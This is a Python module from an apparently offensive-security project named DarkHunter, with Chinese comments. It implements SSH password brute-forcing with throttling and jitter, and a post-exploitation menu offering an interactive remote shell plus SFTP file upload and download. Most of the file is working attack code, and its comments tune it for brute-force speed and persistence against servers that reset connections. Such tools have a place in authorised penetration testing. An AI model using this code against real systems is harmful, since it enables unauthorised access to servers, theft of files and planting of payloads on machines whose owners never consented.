#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : DarkHunter
@File    : brute/tools/ssh_tools.py
@Author  : 星澄河阮
@Time    : 2026/6/24 10:26
@脚本说明 :
SSH 连接、命令交互、文件传输工具模块

【设计要点】
1. SSHUtil:客户端封装,负责连接 / 交互终端 / SFTP 上传下载,支持 with 语句
2. try_ssh_login:轻量爆破入口,返回 LoginResult 4 态(对齐 mysql/redis_brute)
3. M4:AuthenticationException 等异常路径主动 close client,避免 transport 泄漏
4. delay 节流下放到 worker 入口(per-worker jitter,±30%),主循环不 sleep
5. SFTP 走 paramiko 原生 client.open_sftp(),不另起连接
6. interactive_shell 跨平台:Windows select 不可用,改 channel.recv_ready() 轮询
"""
from __future__ import annotations

import paramiko
import logging
import random
import socket
import time
import select
import platform

from .login_result import LoginResult, LoginStatus

logger = logging.getLogger(__name__)


class SSHUtil:
    """SSH 客户端工具，支持快速验证、交互终端、文件传输"""

    def __init__(self, host, port=22, username='root', password=None, timeout=3):
        self.host = host
        self.port = port
        self.username = username
        self.password = password
        self.timeout = timeout
        self.client = None
        self._connect()

    def _connect(self):
        """建立 SSH 连接

        参数说明 (Round 2 实测依据):
        - timeout / banner_timeout / auth_timeout 全部 = self.timeout(默认 10s)
          测 5/10/15 三档 req/s 在 4.4-4.8 抖动,无显著差异(2026-06-27 实测 88.66:22)
          但 timeout=10s 偶发 8000s 长尾(服务端过载 banner 超时),timeout=15s 最稳;
          默认 10s 是 D7 修复误判的折中,慢网建议 15+
        - compress=True (实测保留):
          True 4.5 req/s vs False 4.0 req/s(False 反而慢 -13.8%);
          OpenSSH 7.4 协商会尝试压缩,客户端 False 会走不同密码套件反而更慢
        - look_for_keys=False / allow_agent=False:
          爆破场景禁掉 ~/.ssh/id_rsa + ssh-agent,否则会卡在 key 扫描
        """
        try:
            self.client = paramiko.SSHClient()
            self.client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            self.client.connect(
                hostname=self.host,
                port=self.port,
                username=self.username,
                password=self.password,
                timeout=self.timeout,
                banner_timeout=self.timeout,
                auth_timeout=self.timeout,
                look_for_keys=False,
                allow_agent=False,
                compress=True
            )
            transport = self.client.get_transport()
            if transport and transport.is_active():
                logger.debug(f"SSH 连接成功: {self.host}:{self.port} 用户 {self.username}")
            else:
                raise paramiko.SSHException("传输层未激活")
        except paramiko.AuthenticationException:
            # M4:爆破场景下每次密码错都触发 AuthenticationException,
            # 必须 close client 释放 transport 线程/socket,否则泄漏 zombie transport
            if self.client:
                self.client.close()
            raise
        except paramiko.SSHException as e:
            # banner 错误 = 爆破命中后 SSH server 拒绝后续并发连接的预期副作用
            # 其他 SSH 异常(认证方式不支持 / 协议错误)保留 ERROR 级别方便排查
            if "Error reading SSH protocol banner" in str(e):
                logger.debug(f"SSH banner 拒绝(常见于爆破): {e}")
            else:
                logger.error(f"SSH 连接失败: {e}")
            if self.client:
                self.client.close()
            raise
        except Exception as e:
            logger.error(f"SSH 连接失败: {e}")
            if self.client:
                self.client.close()
            raise

    def close(self):
        if self.client:
            try:
                self.client.close()
            except Exception:
                pass

    def __enter__(self):
        return self

    def __exit__(self, exc_type, exc_val, exc_tb):
        self.close()

    def is_connected(self):
        transport = self.client.get_transport() if self.client else None
        return transport is not None and transport.is_active()

    # ---------- 后利用功能 ----------
    def interactive_shell(self) -> None:
        """交互式终端(进入后输入命令,实时回显,输入 q/quit/exit 退出)

        实现细节:
        - invoke_shell 申请 PTY 通道
        - _recv_all 非阻塞读取(Windows 走 recv_ready 轮询,非 Windows 走 select)
        - 命令发送后 sleep 0.3s 缓冲服务端响应
        """
        if not self.is_connected():
            print("[-] SSH 连接已断开")
            return

        channel = self.client.invoke_shell()
        # 读取初始横幅
        time.sleep(0.5)
        output = self._recv_all(channel)
        print(output, end='')

        print("进入交互式终端，输入 'q' / 'quit' / 'exit' 返回上层菜单")
        while True:
            command = input()
            if command.strip().lower() in ('q', 'quit', 'exit'):
                print("退出交互终端")
                break
            channel.send(command + '\n')
            time.sleep(0.3)
            result = self._recv_all(channel)
            print(result)
        channel.close()

    def _recv_all(self, channel, timeout=0.5) -> str:
        """非阻塞读取 channel 数据直到 timeout 秒内无新数据(跨平台)

        :param channel: paramiko Channel(由 invoke_shell() 获取)
        :param timeout: 总等待秒数(默认 0.5s)
        :return: 解码后的 UTF-8 字符串(失败字符 errors="replace" 替换)
        """
        data = b''
        end_time = time.time() + timeout
        if platform.system() == 'Windows':
            # Windows 下 select 不支持非 socket，改用 recv_ready 轮询
            while time.time() < end_time:
                if channel.recv_ready():
                    try:
                        chunk = channel.recv(4096)
                        if not chunk:
                            break
                        data += chunk
                    except Exception:
                        break
                else:
                    time.sleep(0.05)
        else:
            while time.time() < end_time:
                r, _, _ = select.select([channel], [], [], 0.1)
                if channel in r:
                    try:
                        chunk = channel.recv(4096)
                        if not chunk:
                            break
                        data += chunk
                    except Exception:
                        break
                else:
                    time.sleep(0.05)
        return data.decode('utf-8', errors='replace')

    def upload_file(self, local_path: str, remote_path: str) -> None:
        """SFTP 上传本地文件到远端

        :param local_path: 本地文件路径(不存在 / 无权限 → 抛 OSError)
        :param remote_path: 远端目标绝对路径(目录需已存在)
        :raises Exception: SFTP 错误(权限 / 磁盘满 / 路径不存在)统一打印不重抛
        """
        if not self.is_connected():
            print("[-] SSH 连接已断开")
            return
        try:
            sftp = self.client.open_sftp()
            sftp.put(local_path, remote_path)
            sftp.close()
            print(f"[+] 上传成功: {local_path} → {remote_path}")
            logger.info(f"文件上传: {local_path} -> {remote_path}")
        except Exception as e:
            logger.error(f"上传失败: {e}")
            print(f"[-] 上传失败: {e}")

    def download_file(self, remote_path: str, local_path: str) -> None:
        """SFTP 下载远端文件到本地

        :param remote_path: 远端文件绝对路径(不存在 → 抛 IOError)
        :param local_path: 本地目标路径(目录需已存在)
        :raises Exception: SFTP 错误统一打印不重抛
        """
        if not self.is_connected():
            print("[-] SSH 连接已断开")
            return
        try:
            sftp = self.client.open_sftp()
            sftp.get(remote_path, local_path)
            sftp.close()
            print(f"[+] 下载成功: {remote_path} → {local_path}")
            logger.info(f"文件下载: {remote_path} -> {local_path}")
        except Exception as e:
            logger.error(f"下载失败: {e}")
            print(f"[-] 下载失败: {e}")

    def run_menu(self) -> None:
        """启动后利用菜单(交互式:命令交互 / 文件上传 / 文件下载 / 退出)

        选项:
        - 1: 调 interactive_shell 进入交互终端
        - 2: 提示输入本地 / 远端路径,调 upload_file
        - 3: 提示输入远端 / 本地路径,调 download_file
        - 0: 安全退出
        - 其它: 提示输入有误,继续循环
        """
        while True:
            print("\n====== 智慧SSH安全终端 ======")
            print("1. 命令交互")
            print("2. 文件上传")
            print("3. 文件下载")
            print("0. 安全退出")
            choice = input("请输入您的选择: ").strip()
            if choice == '1':
                self.interactive_shell()
            elif choice == '2':
                local = input("请输入本地文件路径: ").strip()
                remote = input("请输入远程目标路径: ").strip()
                self.upload_file(local, remote)
            elif choice == '3':
                remote = input("请输入远程目标路径: ").strip()
                local = input("请输入本地文件路径: ").strip()
                self.download_file(remote, local)
            elif choice == '0':
                print("安全退出")
                break
            else:
                print("输入有误，请重新输入")


def try_ssh_login(host, port, username, password, timeout=3, delay=0):
    """轻量验证函数,用于爆破 — 返回 LoginResult(与 try_redis/mysql/web_login 对齐)

    D1 修订:从返回 ('success'|'denied'|'error', msg) tuple 改成返回 LoginResult,
    错误分类与项目其他爆破工具对齐:
    - 认证成功 → SUCCESS
    - paramiko.AuthenticationException → DENIED(可继续)
    - socket.timeout / OSError(Connection refused / reset / unreachable 等) → UNREACHABLE
      (此前被吞到 'error' 计入 error_count,实际只是网络层问题 — ssh_brute 主循环也据此区分)
    - paramiko.SSHException 中 "Error reading SSH protocol banner" → UNREACHABLE
      (Round 5 实测:服务端并发过载 reset 触发 WinError 10054,paramiko 包成 SSHException
      抛出,实为网络层问题,误归 ERROR 会让 max_errors=100 提前停)
    - 其他 paramiko.SSHException → ERROR(计入 error_count)
    - 末位兜底:5 个具体异常(对齐 mysql_utils.L10),防止静默吞 MemoryError

    D2 修订:delay > 0 时在 worker 入口 sleep(带 ±30% jitter),与 mysql/redis_brute 对齐 —
    此前 delay 放在主循环,30 线程 + 0.1s delay 实际并发被压成 ~10 QPS。
    """
    if delay > 0:
        time.sleep(delay * random.uniform(0.7, 1.3))
    try:
        with SSHUtil(host, port, username, password, timeout) as ssh:
            msg = f"[+] {host}:{port} 存在弱口令 {username} / {password}"
            return LoginResult(status=LoginStatus.SUCCESS, password=password, error_msg=msg)
    except paramiko.AuthenticationException:
        return LoginResult(status=LoginStatus.DENIED, password=password)
    except (socket.timeout, OSError) as e:
        # 网络层错误 — 不计入 error_count,继续爆破
        return LoginResult(status=LoginStatus.UNREACHABLE, password=password,
                           error_msg=f"连接错误: {e}")
    except paramiko.SSHException as e:
        # Round 5:区分 banner reset (UNREACHABLE) vs 协议错 (ERROR)
        # banner 错误是服务端 reset,网络层问题;其他 SSHException 是协议/密钥格式错
        if "Error reading SSH protocol banner" in str(e):
            logger.debug(f"SSH banner reset (服务端拒绝,预期): {e}")
            return LoginResult(status=LoginStatus.UNREACHABLE, password=password,
                               error_msg=f"banner 错误: {e}")
        return LoginResult(status=LoginStatus.ERROR, password=password, error_msg=str(e))
    except (ValueError, UnicodeDecodeError, AttributeError, KeyError, IndexError) as e:
        # 末位兜底 — paramiko 不会触发这些,但防止静默吞 MemoryError/RecursionError 等
        return LoginResult(status=LoginStatus.ERROR, password=password,
                           error_msg=f"协议解析异常 ({type(e).__name__}): {e}")
